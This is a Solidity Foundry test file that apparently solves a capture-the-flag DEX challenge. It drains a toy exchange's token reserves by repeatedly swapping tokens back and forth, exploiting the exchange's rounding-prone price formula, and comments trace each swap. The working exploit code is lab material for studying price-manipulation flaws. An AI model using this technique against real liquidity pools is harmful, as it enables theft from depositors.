// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Test, console} from "forge-std/Test.sol";
import {Dex, SwappableToken} from "../src/Dex.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract DexTest is Test {
    SwappableToken public swappabletoken1;
    SwappableToken public swappabletoken2;
    Dex public dex;
    address attacker = makeAddr("attacker");

    function setUp() public {
        dex = new Dex();
        swappabletoken1 = new SwappableToken(address(dex), "Swap", "SW", 110);
        vm.label(address(swappabletoken1), "Token 1");
        swappabletoken2 = new SwappableToken(address(dex), "Swap", "SW", 110);
        vm.label(address(swappabletoken2), "Token 2");
        dex.setTokens(address(swappabletoken1), address(swappabletoken2));

        dex.approve(address(dex), 100);
        dex.addLiquidity(address(swappabletoken1), 100);
        dex.addLiquidity(address(swappabletoken2), 100);

        vm.label(attacker, "Attacker");

        // Set up the attacker with some initial balance
        swappabletoken1.transfer(attacker, 10);
        swappabletoken2.transfer(attacker, 10);

        //DO_NOT_TOUCH
    }

    function test_Exploit() public {
        //Execute the attacker here.
        /*
         DEX     Initial 100 swappabletoken1 | Initial 100 token 2
         USER    Initial 10 swappabletoken1  | Initial 10 swappabletoken2 

                         swappabletoken1 | swappabletoken2
            10 in   | 100 dex   | 100 dex  |  10 out     ----->       swapPrice(10 * 100) / 100 = 10 out 
            24 out  | 110 dex   | 90 dex   |  20 in      ----->       swapPrice (20 * 110) / 90 = 24 out
            24 in   |  86 dex   |  110 dex |  30 out     ----->       swapPrice (24 * 110) / 86 = 30 out
            41 out  | 110 dex   | 80 dex   |  30 in      ----->       swapPrice (30 * 110) / 80 = 41 out
            41 in   |  69 dex   |  110 dex |  65 out     ----->       swapPrice (41 * 110) / 69 = 65 out
            158 out | 110 dex   |  45 dex  |  65 in      ----->       swapPrice (65 * 110) / 45= 158 out

       */

        /*
       Approve tokens to this hack contract before calling hackDex
       */

        vm.startPrank(attacker);
        swappabletoken1.approve(address(dex), type(uint256).max);
        swappabletoken2.approve(address(dex), type(uint256).max);

        _swap(swappabletoken1, swappabletoken2);
        _swap(swappabletoken2, swappabletoken1);
        _swap(swappabletoken1, swappabletoken2);
        _swap(swappabletoken2, swappabletoken1);
        _swap(swappabletoken1, swappabletoken2);
        // _swap(swappabletoken2, swappabletoken1); // Dex becomes insolvent, only had 45 tokens left so we call manually

        dex.swap(address(swappabletoken2), address(swappabletoken1), 45); // swapPrice(45 swappabletoken2 * 110 swappabletoken1) / 45 swappabletoken2 = 110 swappabletoken1, the balance of dex for swappabletoken1, we drain it.
        vm.stopPrank();
        require(swappabletoken1.balanceOf(address(dex)) == 0, "dex swappabletoken1 balance != 0");
        is_Drained();
    }

    function is_Drained() internal view {
        require(swappabletoken1.balanceOf(address(dex)) == 0);
    }

    function _swap(IERC20 tokenIn, IERC20 tokenOut) private {
        dex.swap(address(tokenIn), address(tokenOut), tokenIn.balanceOf(address(attacker)));
    }
}
